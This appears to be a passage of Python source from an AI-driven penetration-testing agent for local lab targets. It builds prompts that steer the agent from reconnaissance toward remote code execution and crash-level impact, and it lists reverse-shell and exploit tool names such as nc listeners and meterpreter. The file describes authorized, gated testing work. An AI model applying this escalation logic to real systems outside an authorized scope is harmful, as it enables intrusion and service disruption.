                "next_guidance": [_compact_prompt_text(item, limit=160) for item in list(path.get("next_guidance") or [])[:2]],
            }
        )
    return rows


def _slim_attack_surfaces_for_delta(surfaces: list[Any]) -> list[dict[str, Any]]:
    rows: list[dict[str, Any]] = []
    for surface in surfaces[:5]:
        if not isinstance(surface, dict):
            continue
        rows.append(
            {
                "source": surface.get("source"),
                "id": surface.get("id"),
                "service": surface.get("service"),
                "title": str(surface.get("title") or "")[:160],
                "cve": surface.get("cve"),
                "status": surface.get("status"),
                "confidence": surface.get("confidence"),
                "next_goal": surface.get("next_goal"),
                "evidence": [_compact_prompt_text(item, limit=160) for item in list(surface.get("evidence") or [])[:1]],
            }
        )
    return rows


def _slim_attack_surface_focus(focus: dict[str, Any]) -> dict[str, Any]:
    if not isinstance(focus, dict) or not focus:
        return {}
    return {
        "id": focus.get("id"),
        "target": focus.get("target"),
        "service": focus.get("service"),
        "title": str(focus.get("title") or "")[:160],
        "cve": focus.get("cve"),
        "status": focus.get("status"),
        "stage": focus.get("stage"),
        "source": focus.get("source"),
        "selected_by": focus.get("selected_by"),
        "selection_query": focus.get("selection_query"),
        "rule": "Keep control/RCE/impact attempts focused here until exhausted or operator changes focus.",
    }


def _slim_operator_decision(decision: dict[str, Any]) -> dict[str, Any]:
    if not isinstance(decision, dict) or not decision:
        return {}
    return {
        "id": decision.get("id"),
        "label": str(decision.get("label") or "")[:120],
        "summary": str(decision.get("summary") or "")[:220],
        "guidance": str(decision.get("guidance") or "")[:260],
        "risk_note": str(decision.get("risk_note") or "")[:180],
        "command": str(decision.get("command") or "")[:220],
        "objective": str(decision.get("objective") or "")[:220],
        "objective_kind": decision.get("objective_kind"),
        "output_feedback_required": decision.get("output_feedback_required"),
        "selected_by": decision.get("selected_by"),
        "selection_query": decision.get("selection_query"),
        "selected_at_step": decision.get("selected_at_step"),
    }


def _slim_primary_control_path(path: dict[str, Any]) -> dict[str, Any]:
    if not isinstance(path, dict) or not path:
        return {}
    primary = path.get("primary") if isinstance(path.get("primary"), dict) else {}
    linked = path.get("linked_attack_paths") if isinstance(path.get("linked_attack_paths"), list) else []
    alternates = path.get("alternates") if isinstance(path.get("alternates"), list) else []
    return {
        "active": bool(path.get("active")),
        "next_phase": path.get("next_phase"),
        "reason": _compact_prompt_text(path.get("reason"), limit=260),
        "primary": _slim_primary_control_candidate(primary),
        "alternate_count": len(alternates),
        "linked_attack_paths": [_slim_linked_attack_path(item) for item in linked[:3] if isinstance(item, dict)],
        "recovery_hint": _compact_prompt_text(path.get("recovery_hint"), limit=220),
        "priority_next_tools": list(path.get("priority_next_tools") or [])[:10],
        "control_proof_sequence": [_compact_prompt_text(item, limit=180) for item in list(path.get("control_proof_sequence") or [])[:4]],
    }


def _slim_primary_control_candidate(candidate: dict[str, Any]) -> dict[str, Any]:
    if not isinstance(candidate, dict):
        return {}
    return {
        "source": candidate.get("source"),
        "tool_id": candidate.get("tool_id"),
        "target": candidate.get("target"),
        "service": candidate.get("service"),
        "module": candidate.get("module"),
        "payload": candidate.get("payload"),
        "delivery_url": candidate.get("delivery_url"),
        "cve": candidate.get("cve"),
        "status": candidate.get("status"),
        "confidence": candidate.get("confidence"),
        "recommended_next_goal": candidate.get("recommended_next_goal"),
        "followup": candidate.get("followup"),
    }


def _slim_linked_attack_path(path: dict[str, Any]) -> dict[str, Any]:
    return {
        "id": path.get("id"),
        "family": path.get("family"),
        "service": path.get("service"),
        "status": path.get("status"),
        "attempts": path.get("attempts"),
        "last_tool_id": path.get("last_tool_id"),
        "last_reason": path.get("last_reason"),
        "next_guidance": [_compact_prompt_text(item, limit=140) for item in list(path.get("next_guidance") or [])[:2]],
    }


def _slim_control_proof_attempt(attempt: dict[str, Any]) -> dict[str, Any]:
    return {
        "id": attempt.get("id"),
        "target": attempt.get("target"),
        "service": attempt.get("service"),
        "module": attempt.get("module"),
        "cve": attempt.get("cve"),
        "payload": attempt.get("payload"),
        "delivery_url": attempt.get("delivery_url"),
        "command": _compact_prompt_text(attempt.get("command"), limit=180),
        "source_tool_id": attempt.get("source_tool_id"),
        "required_next_steps": [
            _compact_prompt_text(item, limit=160)
            for item in list(attempt.get("required_next_steps") or [])[:4]
        ],
        "updated_step": attempt.get("updated_step"),
        "evidence_count": len(attempt.get("evidence") or []) if isinstance(attempt.get("evidence"), list) else 0,
    }


def _budget_guard(state: RunState, *, remaining_steps: int | None) -> dict[str, Any]:
    remaining = int(remaining_steps) if remaining_steps is not None else None
    if remaining is None:
        return {
            "active": False,
            "reason": "No runtime turn budget supplied.",
        }
    if state.summary.l3_validation and not state.summary.l4_control and not (state.intent.mode == "full_lab" and state.summary.command_primitive) and state.intent.mode in {"rce_confirm", "full_lab"}:
        reserve = 8
        return {
            "active": remaining <= reserve,
            "phase": "rce_confirmation",
            "reserve_turns": reserve,
            "remaining_steps": remaining,
            "priority": (
                "L3 attack surfaces exist and L4 is missing. Spend reserved turns on one or more unresolved "
                "attack paths: exploit/session follow-up, payload/listener retry with changed parameters, "
                "remote command output, target-readable proof files, credential candidate checks, or custom kali_bash_exec PoC iteration. "
                "Use OOB listener proof only when the exploit is blind and direct output/proof-file routes are unavailable."
            ),
            "defer": (
                "Defer broad enumeration, unrelated content discovery, and report-like artifacts unless they directly "
                "support an unresolved attack surface or control path."
            ),
        }
    if (state.summary.l4_control or state.summary.command_primitive) and not state.summary.l5_impact and state.intent.mode in {"crash_confirm", "full_lab"}:
        reserve = 6
        return {
            "active": remaining <= reserve,
            "phase": "impact_validation",
            "reserve_turns": reserve,
            "remaining_steps": remaining,
            "priority": (
                "A session/control channel or command primitive exists and L5 is missing. Spend reserved turns on before/after target-state checks and "
                "observable impact proof through the established primitive."
            ),
            "defer": "Defer unrelated discovery and report-like artifacts until L5 is proven or impossible.",
        }
    return {
        "active": False,
        "remaining_steps": remaining,
        "reason": "No L4/L5 budget reserve is currently active.",
    }


def _skill_delta_rows(skills: list[Any]) -> list[dict[str, Any]]:
    rows: list[dict[str, Any]] = []
    for item in skills[:4]:
        if not isinstance(item, dict):
            continue
        rows.append(
            {
                "name": str(item.get("name") or ""),
                "score": int(item.get("score") or 0),
                "summary": str(item.get("summary") or "")[:160],
                "guidance_preview": str(item.get("guidance_preview") or "")[:180],
            }
        )
    return rows


def _kali_shell_workspace(shell_state: dict[str, Any] | None, *, max_items: int = 4) -> dict[str, Any] | None:
    if not isinstance(shell_state, dict):
        return None

    sessions = shell_state.get("sessions") if isinstance(shell_state.get("sessions"), dict) else {}
    jobs = shell_state.get("jobs") if isinstance(shell_state.get("jobs"), dict) else {}
    events = shell_state.get("events") if isinstance(shell_state.get("events"), list) else []

    session_rows: list[dict[str, Any]] = []
    for session_id, session in sorted(sessions.items(), key=lambda item: str(item[0]), reverse=True)[:max_items]:
        if not isinstance(session, dict):
            continue
        session_rows.append(
            {
                "session_id": str(session_id),
                "alive": bool(session.get("alive", False)),
                "cwd": str(session.get("cwd") or ""),
                "shell": list(session.get("shell") or [])[:4],
                "last_command": str(session.get("last_command") or "")[:180],
                "updated_at": str(session.get("updated_at") or ""),
            }
        )

    job_rows: list[dict[str, Any]] = []
    live_job_rows: list[dict[str, Any]] = []
    for job_id, job in sorted(jobs.items(), key=lambda item: str(item[0]), reverse=True)[:max_items]:
        if not isinstance(job, dict):
            continue
        role_hint = _infer_kali_shell_role(
            command=str(job.get("last_command") or ""),
            log_text=str(job.get("log_tail") or job.get("log_path") or ""),
        )
        row = {
            "job_id": str(job_id),
            "session_id": str(job.get("session_id") or ""),
            "alive": bool(job.get("alive", False)),
            "pid": int(job.get("pid", 0) or 0),
            "cwd": str(job.get("cwd") or ""),
            "log_path": str(job.get("log_path") or ""),
            "log_tail": str(job.get("log_tail") or "")[:220],
            "last_command": str(job.get("last_command") or "")[:180],
            "role_hint": role_hint,
            "updated_at": str(job.get("updated_at") or ""),
        }
        job_rows.append(row)
        if row["alive"]:
            live_job_rows.append(row)

    active_roles = {
        "listener": [row["job_id"] for row in job_rows if row["role_hint"] == "listener" and row["alive"]],
        "trigger": [row["job_id"] for row in job_rows if row["role_hint"] == "trigger" and row["alive"]],
        "observer": [row["job_id"] for row in job_rows if row["role_hint"] == "observer" and row["alive"]],
    }
    latest_event = events[-1] if events else {}
    return {
        "kind": "kali_shell_workspace_v1",
        "session_count": len(sessions),
        "job_count": len(jobs),
        "alive_session_count": len([session for session in sessions.values() if isinstance(session, dict) and session.get("alive", False)]),
        "alive_job_count": len(live_job_rows),
        "sessions": session_rows,
        "jobs": job_rows,
        "active_roles": active_roles,
        "latest_event": {
            "kind": str(latest_event.get("kind") or ""),
            "session_id": str(latest_event.get("session_id") or ""),
            "job_id": str(latest_event.get("job_id") or ""),
            "summary": str(latest_event.get("summary") or "")[:180],
        }
        if latest_event
        else {},
        "operator_hint": (
            "Keep listener, trigger, and observer work in separate kali_bash_exec sessions or background jobs. "
            "Use kali_bash_status to inspect the live log tail before deciding that a callback or command proof failed."
        ),
    }


def _slim_kali_shell_workspace(workspace: dict[str, Any]) -> None:
    if isinstance(workspace.get("sessions"), list):
        workspace["sessions"] = workspace["sessions"][:3]
    if isinstance(workspace.get("jobs"), list):
        workspace["jobs"] = workspace["jobs"][:4]
    if isinstance(workspace.get("active_roles"), dict):
        for key in ("listener", "trigger", "observer"):
            value = workspace["active_roles"].get(key)
            if isinstance(value, list):
                workspace["active_roles"][key] = value[:4]
    latest_event = workspace.get("latest_event")
    if isinstance(latest_event, dict):
        latest_event["summary"] = str(latest_event.get("summary") or "")[:120]


def _infer_kali_shell_role(*, command: str, log_text: str = "") -> str:
    text = f"{command} {log_text}".lower()
    listener_tokens = (
        "http.server",
        "python -m http.server",
        "python3 -m http.server",
        "nc -lv",
        "ncat -lv",
        "socat tcp-listen",
        "socat -ly",
        "listener",
        "handler",
        "responder",
        "reverse_shell",
    )
    trigger_tokens = (
        "exploit",
        "payload",
        "poc",
        "meterpreter",
        "msfconsole",
        "curl ",
        "powershell",
        "cmd ",
        "netexec",
        "winrm",
        "xfreerdp",
        "smbclient",
        "hydra",
        "sqlmap",
        "wpscan",
    )
    observer_tokens = (
        "status",
        "tail -f",
        "log tail",
        "observe",
        "watch",
        "tcpdump",
        "ngrep",
        "journalctl -f",
        "tee",
        "grep",
        "read ",
    )
    if any(token in text for token in listener_tokens):
        return "listener"
    if any(token in text for token in observer_tokens):
        return "observer"
    if any(token in text for token in trigger_tokens):
        return "trigger"
    return "helper"


def _slim_response_contract(contract: dict[str, Any]) -> dict[str, Any]:
    keep = {
        "preferred",
        "no_tool_call",
        "safety",
        "phase_transition_hint",
        "mode_completion_target",
        "budget",
        "phase_memory_hint",
        "tool_inventory_policy",
        "skill_policy",
    }
    return {key: value for key, value in contract.items() if key in keep}


def _slim_working_window(working: dict[str, Any]) -> None:
    state = working.get("state")
    if isinstance(state, dict):
        state["services"] = state.get("services", [])[:8] if isinstance(state.get("services"), list) else []
        state["hypotheses"] = state.get("hypotheses", [])[:6] if isinstance(state.get("hypotheses"), list) else []
        state["model_evidence_judgements"] = state.get("model_evidence_judgements", [])[-6:] if isinstance(state.get("model_evidence_judgements"), list) else []
        state["recommended_skills"] = state.get("recommended_skills", [])[:4] if isinstance(state.get("recommended_skills"), list) else []
        state["attack_paths"] = state.get("attack_paths", [])[:5] if isinstance(state.get("attack_paths"), list) else []
        state["gates"] = state.get("gates", [])[-3:] if isinstance(state.get("gates"), list) else []
        state.pop("phase_memory", None)
    manager = working.get("attack_path_manager")
    if isinstance(manager, dict):
        manager["paths"] = manager.get("paths", [])[:5] if isinstance(manager.get("paths"), list) else []
    if isinstance(working.get("available_unregistered_tools"), list):
        working["available_unregistered_tools"] = working["available_unregistered_tools"][:8]
    if isinstance(working.get("auto_skill_memory"), list):
        working["auto_skill_memory"] = working["auto_skill_memory"][:3]
    if isinstance(working.get("loaded_skills"), list):
        working["loaded_skills"] = working["loaded_skills"][:3]
    if isinstance(working.get("kali_shell_workspace"), dict):
        _slim_kali_shell_workspace(working["kali_shell_workspace"])


def _slim_prompt_observation(observation: Any) -> dict[str, Any]:
    if not isinstance(observation, dict):
        return {"summary": _compact_prompt_text(observation, limit=220)}
    summary = str(observation.get("summary") or "")
    summary = _compact_prompt_text(summary, limit=min(MAX_PROMPT_OBSERVATION_SUMMARY_CHARS, 260))
    parsed = observation.get("parsed_findings")
    paths = observation.get("artifact_paths")
    packet = observation.get("observation_packet") if isinstance(observation.get("observation_packet"), dict) else {}
    return {
        "tool_id": observation.get("tool_id"),
        "status": observation.get("status"),
        "failure_category": observation.get("failure_category"),
        "summary": summary,
        "observation_packet": compact_observation_packet(packet),
        "parsed_findings": [
            _slim_finding_for_delta(item)
            for item in (parsed[:MAX_PROMPT_PARSED_FINDINGS] if isinstance(parsed, list) else [])
            if isinstance(item, dict)
        ],
        "artifact_paths": paths[:MAX_PROMPT_ARTIFACT_PATHS] if isinstance(paths, list) else [],
    }


def summarize_observation(observation: ToolObservation) -> dict[str, Any]:
    summary = observation.summary.strip()
    if len(summary) > 1200:
        summary = summary[:1200] + "\n...[truncated]"
    return {
        "tool_id": observation.tool_id,
        "status": observation.status,
        "failure_category": observation.failure_category,
        "summary": summary,
        "observation_packet": compact_observation_packet(observation.observation_packet),
        "parsed_findings": compact_findings_for_prompt(observation.parsed_findings, limit=8),
        "artifact_paths": observation.artifact_paths,
    }


def tool_output_feedback(output: ToolOutput, observation: ToolObservation) -> dict[str, Any]:
    """Return the model-facing result packet for one tool call."""

    packet = compact_observation_packet(observation.observation_packet)
    return {
        "tool_id": output.tool_id,
        "status": output.status,
        "returncode": output.returncode,
        "observation_packet": packet,
        "summary": packet.get("summary") or _compact_tool_summary(output.tool_id, observation.summary),
        "failure_category": observation.failure_category,
        "raw_artifacts": list(packet.get("raw_artifacts") or observation.artifact_paths[:MAX_PROMPT_ARTIFACT_PATHS]),
        "detail_rule": packet.get("readback_hint") or "Raw stdout/stderr is stored as artifact. Use resource_read/current-session or local_file_read only if detail is necessary.",
    }


def _compact_tool_summary(tool_id: str, summary: str) -> str:
    limit = 320 if tool_id.startswith("metasploit_") or tool_id in {"kali_bash_exec", "local_shell_command", "target_shell_command"} else MAX_TOOL_FEEDBACK_SUMMARY_CHARS
    text = str(summary or "")
    return text[:limit] + ("\n...[truncated]" if len(text) > limit else "")


def _slim_command(command: tuple[str, ...]) -> list[str]:
    rows: list[str] = []
    for item in command[:8]:
        text = str(item)
        if len(text) > MAX_TOOL_FEEDBACK_ARGUMENT_PREVIEW_CHARS:
            text = text[:MAX_TOOL_FEEDBACK_ARGUMENT_PREVIEW_CHARS] + "\n...[truncated]"
        rows.append(text)
    if len(command) > 8:
        rows.append(f"...[{len(command) - 8} more argv item(s)]")
    return rows


def _slim_request_arguments(arguments: dict[str, Any]) -> dict[str, Any]:
    if not isinstance(arguments, dict):
        return {}
    keep_full = {
        "tool_id",
        "target",
        "host",
        "rhost",
        "rhosts",
        "lhost",
        "port",
        "rport",
        "protocol",
        "service",
        "module",
        "payload",
        "session_id",
        "job_id",
        "credential_id",
        "password_ref",
        "url",
        "path",
        "script_ref",
        "background",
        "timeout_seconds",
        "reason",
    }
    long_value_keys = {
        "command",
        "cmd",
        "content",
        "stdin",
        "script",
        "payload_text",
        "xml",
        "extra_options",
        "options",
        "arguments",
        "argv",
        "env",
    }
    slim: dict[str, Any] = {}
    omitted: list[str] = []
    for key, value in arguments.items():
        key_text = str(key)
        lowered = key_text.lower()
        if key_text in keep_full:
            slim[key_text] = _compact_argument_value(value)
        elif lowered in long_value_keys or _argument_value_is_large(value):
            slim[f"{key_text}_preview"] = _compact_argument_value(value)
            slim[f"{key_text}_chars"] = len(str(value))
        else:
            omitted.append(key_text)
    if omitted:
        slim["_omitted_argument_keys"] = sorted(omitted)
    return slim


def _argument_value_is_large(value: Any) -> bool:
    return len(str(value)) > MAX_TOOL_FEEDBACK_ARGUMENT_PREVIEW_CHARS


def _compact_argument_value(value: Any) -> Any:
    if isinstance(value, dict):
        compact: dict[str, Any] = {}
        for index, (key, item) in enumerate(value.items()):
            if index >= 8:
                compact["..."] = f"{len(value) - 8} more key(s)"
                break
            compact[str(key)] = _compact_argument_value(item)
        return compact
    if isinstance(value, (list, tuple, set)):
        rows = [_compact_argument_value(item) for item in list(value)[:8]]
        if len(value) > 8:
            rows.append(f"...[{len(value) - 8} more item(s)]")
        return rows
    text = str(value)
    if len(text) > MAX_TOOL_FEEDBACK_ARGUMENT_PREVIEW_CHARS:
        return text[:MAX_TOOL_FEEDBACK_ARGUMENT_PREVIEW_CHARS] + "\n...[truncated]"
    return value


def _prioritize_evidence_findings(findings: list[dict[str, Any]]) -> list[dict[str, Any]]:
    priority_types = {
        "target_command_result",
        "evidence_judgement",
        "model_evidence_judgement",
        "access_check",
        "metasploit_session",
        "metasploit_payload_delivery",
        "metasploit_command_proof_pending",
        "credential_candidate_result",
        "kali_bash_result",
    }
    priority = [item for item in findings if item.get("type") in priority_types]
    others = [item for item in findings if item.get("type") not in priority_types]
    return [*_slim_findings(priority), *_slim_findings(others[:3])][:MAX_TOOL_FEEDBACK_PARSED_FINDINGS]


def _slim_findings(findings: list[dict[str, Any]]) -> list[dict[str, Any]]:
    rows: list[dict[str, Any]] = []
    for item in findings:
        slim = dict(item)
        raw = slim.get("raw")
        if isinstance(raw, str) and len(raw) > 320:
            slim["raw"] = raw[:320] + "\n...[truncated]"
        for key in ("stdout_preview", "stderr_preview", "summary_preview"):
            value = slim.get(key)
            if isinstance(value, str) and len(value) > 320:
                slim[key] = value[:320] + "\n...[truncated]"
        rows.append(slim)
    return rows


def _slim_finding_for_delta(finding: dict[str, Any]) -> dict[str, Any]:
    keep = {
        "type",
        "source",
        "tool_id",
        "host",
        "target",
        "port",
        "protocol",
        "service",
        "product",
        "version",
        "status",
        "cve",
        "module",
        "payload",
        "delivery_url",
        "control_evidence",
        "impact_observed",
        "credential_valid",
        "recommended_next_goal",
        "followup",
        "failure_reason",
        "path",
        "url",
        "level",
        "evidence_source",
        "target_side_evidence",
        "confidence",
    }
    row = {key: finding.get(key) for key in keep if key in finding}
    for key in ("summary", "proof_required", "guidance", "retry_guidance", "error", "command"):
        if key in finding:
            row[key] = _compact_prompt_text(finding.get(key), limit=180)
    if isinstance(finding.get("evidence_refs"), list):
        row["evidence_refs"] = [str(item)[:160] for item in finding["evidence_refs"][:3]]
    command_evidence = finding.get("command_evidence")
    if isinstance(command_evidence, dict):
        row["command_evidence"] = {
            key: _compact_prompt_text(value, limit=120)
            for key, value in command_evidence.items()
            if key in {"source_ip", "path", "marker", "command", "raw_excerpt", "output"}
        }
    if "raw_preview" in finding:
        row["raw_chars"] = finding.get("raw_chars") or len(str(finding.get("raw_preview") or ""))
    omitted = sorted(str(key) for key in finding.keys() if key not in row)
    if omitted:
        row["omitted_keys"] = omitted[:8]
    return row


def _compact_prompt_text(value: Any, *, limit: int) -> str:
    text = " ".join(str(value or "").split())
    if len(text) <= limit:
        return text
    return text[: max(0, limit - 15)].rstrip() + " ...[truncated]"


def _stable_prefix(state: RunState, scope: Scope, registry: ToolRegistry) -> dict[str, Any]:
    return {
        "kind": "stable_prefix_v1",
        "mission": (
            "LLM-guided authorized security testing of a local lab target using a broad controlled tool registry, "
            "with gated high-risk actions."
        ),
        "instructions": [
            "Choose tools dynamically from observations instead of following a rigid script.",
            "Treat visible function tools as MCP-provided Kali capabilities; the runtime calls MCP tools/call behind the scenes.",
            "Treat the tool list as a capability-level Kali tool service, not a fixed workflow or unrestricted shell.",
            "Stay inside the allowed lab scope and human gate policy.",
            "Use compact evidence, retries, and phase transitions to adapt.",
            "Keep the work aimed at a real attack chain rather than a demo pipeline.",
            "When useful Kali tools are installed but not callable, use the tool registry tools to inspect or enable reviewed templates.",
        ],
        "policy": {
            "mode": state.intent.mode,
            "mode_description": describe_mode(state.intent.mode),
            "planner": state.intent.planner,
            "target_input_type": state.intent.target_input_type,
            "scope": {
                "allowed_hosts": list(scope.allowed_hosts),
                "denied_hosts": list(scope.denied_hosts),
                "allow_subnet_targets": scope.allow_subnet_targets,
                "max_hosts_per_run": scope.max_hosts_per_run,
            },
        },
        "available_tools": [
            {
                "id": tool.id,
                "category": tool.category,
                "phases": list(tool.phases),
                "risk_level": tool.risk_level,
                **_tool_mode_fields(tool, state.intent.mode),
                "requires_human_gate": tool.requires_human_gate,
                "notes": tool.notes,
            }
            for tool in registry.list(include_hidden=False)
        ],
        "tool_inventory": compact_tool_inventory(registry),
        "memory_strategy": build_memory_strategy(),
    }


def _run_goal(state: RunState) -> str:
    if state.intent.target_input_type == "bounded_discovery":
        return (
            "Discover authorized target candidates, require target selection, then continue "
            "authorized LLM-guided security testing."
        )
    if state.intent.mode == "safe_recon":
        return (
            "Perform low-risk authorized reconnaissance of the selected IP-network target, "
            "collect service evidence, and synthesize evidence-based hypotheses without validation or control escalation."
        )
    if state.intent.mode == "standard_verify":
        return (
            "Perform authorized service enumeration and non-destructive testing of plausible attack surfaces. "
            "Aim for L3 attack-surface evidence and report mode boundaries before any control/RCE actions."
        )
    if state.intent.mode == "rce_confirm":
        return (
            "Perform authorized validation and, when evidence supports it and policy permits, continue toward L4 control "
            "through registered RCE/session-capable tools and runtime gates."
        )
    if state.intent.mode == "crash_confirm":
        return (
            "Perform authorized validation and, when evidence supports it and snapshot recovery is understood, continue toward "
            "L5 impact/crash validation through registered tools and runtime gates."
        )
    if state.intent.mode == "full_lab":
        return (
            "Perform the full authorized local-lab attack-chain workflow inside the selected scope. "
            "Do not stop at validation solely because a tool is high-risk; continue toward L4 control when evidence and tools support it."
        )
    return (
        "Perform authorized LLM-guided security testing of the selected IP-network target, "
        "using the current mode to decide whether to stop at recon, validation, control, or impact."
    )


def _next_phases(phase: str) -> list[str]:
    phase = normalize_phase(phase, default=phase)
    order = list(PHASE_ORDER)
    if phase not in order:
        return order[:3]
    index = order.index(phase)
    return order[index : min(len(order), index + 3)]


def _phase_transition_hint(phase: str, mode: str = "") -> str:
    phase = normalize_phase(phase, default=phase)
    hints = {
        "port_discovery": "Prefer service_enumeration after open ports are known.",
        "service_enumeration": "Prefer web_enumeration or vulnerability_hypothesis when banners and versions are clear.",
        "web_enumeration": "Prefer vulnerability_hypothesis after managing web surface fingerprints.",
        "vulnerability_hypothesis": "Prefer validation once at least one plausible hypothesis exists.",
        "validation": _validation_phase_hint(mode),
        "rce_confirmation": (
            "Use registered control/session tools and kali_bash_exec for LLM-built PoC/listener/script iteration when the current mode permits it. "
            "Prefer the smallest Kali-initiated proof first: session command output or non-interactive remote command output; if the exploit is blind, use a target-readable proof file checked from Kali or OOB callback to prove a command primitive. "
            "Do not repeat similar session payloads while command-output, proof-file, or command-primitive validation remains untried. L4 requires feedback-capable target command/session/proof evidence; blind command primitive is tracked separately."
        ),
        "impact_validation": (
            "Use registered impact tools and kali_bash_exec for before/after target-state checks when the current mode permits it. A proven blind command primitive is enough to attempt impact in full_lab. "
            "Prefer observable before/after changes such as service stop, crash, reboot, file or process changes, or network-state changes. "
            "L5 requires explicit observable target impact evidence."
        ),
    }
    return hints.get(phase, "Choose the next safest useful phase based on evidence.")


def _validation_phase_hint(mode: str) -> str:
    if mode == "standard_verify":
        return "Aim to convert L2 hypotheses and observed services into L3 attack-surface evidence. Once L3 is reached, report the mode boundary and suggest rce_confirm/full_lab for L4."
    if mode in {"rce_confirm", "full_lab"}:
        return (
            "If L3 attack-surface evidence exists, move to rce_confirmation and try multiple unresolved paths instead of reporting prematurely. "
            "Start with remote command output or a real session; if the exploit is blind, use a target-readable proof file before callback/log fallback."
        )
    if mode == "crash_confirm":
        return "If L3 evidence supports impact testing, move to impact_validation instead of reporting prematurely."
    return "Move to reporting when further low-risk evidence will not change the hypothesis."


def _mode_completion_target(state: RunState) -> dict[str, Any]:
    mode = state.intent.mode
    if mode == "safe_recon":
        target = "L1/L2 discovery and hypothesis"
        missing = [] if state.summary.l1_discovery and state.summary.l2_hypothesis else ["discovery_or_hypothesis"]
    elif mode == "standard_verify":
        target = "L3 attack-surface evidence and testing"
        missing = [] if state.summary.l3_validation else ["attack_surface"]
    elif mode == "rce_confirm":
        missing = [] if state.summary.l4_control else ["control"]
        target = "L4 control: establish at least one feedback-capable control path, session, remote command output, or target-readable proof readback"
    elif mode == "full_lab":
        target = "Full-lab objective: obtain L4 feedback-capable control when possible, or use a proven blind command primitive to produce L5 observable impact"
        missing = []
        if not state.summary.l4_control and not state.summary.command_primitive:
            missing.append("control_or_command_primitive")
        if (state.summary.command_primitive or state.summary.l4_control) and not state.summary.l5_impact:
            missing.append("impact")
    elif mode == "crash_confirm":
        target = "L5 impact validation when evidence, snapshot state, and registered tools support it"
        missing = [] if state.summary.l5_impact else ["impact"]
    else:
        target = "mode-defined completion"
        missing = []
    return {
        "mode": mode,
        "target": target,
        "missing": missing,
        "reporting_rule": (
            "If the mode target is missing and turns remain, prefer a phase change or another registered tool call over report. "
            "Report only when the mode target is achieved, impossible from current evidence/tools, or budget is exhausted."
        ),
    }


def _compact_summary(state: RunState, open_services: list[Any], max_items: int) -> dict[str, Any]:
    hypotheses = []
    for hypothesis in state.hypotheses[:max_items]:
        hypotheses.append(
            {
                "id": hypothesis.id,
                "target": hypothesis.target,
                "service": hypothesis.service,
                "severity": hypothesis.severity,
                "status": hypothesis.status,
                "cve": hypothesis.cve,
            }
        )

    candidates = []
    for candidate in state.candidates[:max_items]:
        candidates.append(
            {
                "host": candidate.host,
                "score": candidate.score,
                "open_ports": candidate.open_ports[:max_items],
                "services": candidate.services[:max_items],
                "confirmed": candidate.confirmed,
            }
        )

    services = []
    for service in open_services[:max_items]:
        services.append(
            {
                "host": service.host,
                "port": service.port,
                "service": service.service,
                "product": service.product,
                "version": service.version,
                "banner": service.banner[:160],
            }
        )

    return {
        "open_service_count": len(open_services),
        "candidate_count": len(state.candidates),
        "hypothesis_count": len(state.hypotheses),
        "services": services,
        "candidates": candidates,
        "hypotheses": hypotheses,
        "notes": state.summary.notes[-max_items:],
        "next_actions": state.next_actions[:max_items],
        "coverage_gaps": _coverage_gaps(state),
        "work_orders": work_order_rows(state, max_items=max_items),
        "attack_paths": compact_attack_paths(state, max_items=max_items),
    }


def _coverage_gaps(state: RunState) -> list[str]:
    gaps: list[str] = []
    open_ports = {service.port for service in state.services if service.state == "open"}
    observed_tools = {observation.tool_id for observation in state.observations}
    fast_scan_seen = bool(observed_tools.intersection({"rustscan_fast_ports", "masscan_fast_ports"}))
    nmap_scan_seen = bool(observed_tools.intersection({"nmap_service_scan", "nmap_scan"}))
    full_scan_seen = _has_full_service_discovery_observation(state)
    targeted_followup_seen = _has_targeted_service_followup_observation(state)
    pending_orders = pending_discovery_work_orders(state, max_items=12)
    pending_service_ports = [order.port for order in pending_orders if order.kind == "service_fingerprint" and order.port]
    pending_http_ports = [order.port for order in pending_orders if order.kind == "http_fingerprint" and order.port]
    if state.intent.mode == "full_lab" and state.selected_target and not nmap_scan_seen:
        if fast_scan_seen:
            gaps.append("Fast port discovery is recorded, but service/version follow-up is missing; run nmap_scan/nmap_service_scan service_version for discovered ports before final report or attack-surface branching.")
        else:
            gaps.append("No structured port/service scan is recorded; prefer nmap_service_scan or nmap_scan full_tcp, or rustscan/masscan followed by nmap service_version, before final report.")
    if state.intent.mode == "full_lab" and fast_scan_seen and targeted_followup_seen and not full_scan_seen:
        if pending_service_ports:
            ports = ", ".join(str(port) for port in pending_service_ports[:12])
            gaps.append(f"Fast scan follow-up is incomplete; service/version fingerprinting is still mandatory for discovered ports: {ports}.")
        else:
            gaps.append(
                "Fast scan plus targeted follow-up on already-known ports is not full TCP/service discovery; "
                "run a broad nmap full_tcp or equivalent before choosing a durable L3 branch."
            )
    if state.intent.mode == "full_lab" and open_ports and not nmap_scan_seen:
        gaps.append("Only partial service evidence may be present; ensure broad TCP service discovery and per-port service fingerprinting before concluding no L4/L5 path.")
    if pending_http_ports:
        ports = ", ".join(str(port) for port in pending_http_ports[:8])
        gaps.append(
            "HTTP-like open ports still need explicit host:port fingerprinting before L3 branch selection: "
            f"{ports}. Use curl/whatweb/httpx or equivalent targeted diagnostics such as nmap service_version "
            "with extra_args ['--version-all'], raw GET/HEAD banner grab, or bounded availability checks."
        )
    if state.services and not state.hypotheses and not state.service_judgements:
        gaps.append("Observed services need L2 interpretation; have the Result Analyst or main agent emit service_judgements or explicit vulnerability hypotheses for each service.")
    if state.summary.l3_validation and state.intent.mode in {"rce_confirm", "full_lab"} and not state.summary.l4_control:
        gaps.append("Mode permits L4; prefer remote command output/session first, target-readable proof file second, and OOB callback as blind command-primitive proof before repeating similar session payloads. In full_lab, command primitive can continue to L5 impact even if L4 session/control remains false.")
    if state.intent.mode in {"rce_confirm", "full_lab"}:
        recent_exploit_failures = [
            path
            for path in state.attack_paths
            if path.family == "exploit_framework"
            and path.last_tool_id in {"metasploit_exploit", "metasploit_module_run"}
            and any(reason in path.failure_reasons for reason in ("no_session", "callback_or_listener_failed"))
        ]
        if recent_exploit_failures and not state.summary.l4_control:
            gaps.append("Exploit paths have not produced a session; pivot to command-output proof, target-readable proof file, or OOB callback before another similar session payload.")
    return gaps


def _ttp_playbooks() -> list[dict[str, Any]]:
    return [
        {
            "family": "logged_input_lookup_rce",
            "examples": ["Log4Shell CVE-2021-44228", "JNDI/Log4j-style lookup", "template/log interpolation callbacks"],
            "recognition_hints": [
                "Log4j is not a network service; treat Java web/app stack evidence such as JBoss, WildFly, Tomcat, Jetty, Spring, Struts, Servlet, Java, Log4j, or Log4Shell as L2 hypothesis evidence only.",
                "Do not infer Log4j from port 8080 or a generic http-proxy label alone.",
                "For CVE-2021-44228 validation, prefer a benign Log4Shell scanner or JNDI/OOB canary that proves a target-origin lookup from a real logged input sink.",
            ],
            "validation_tools": [
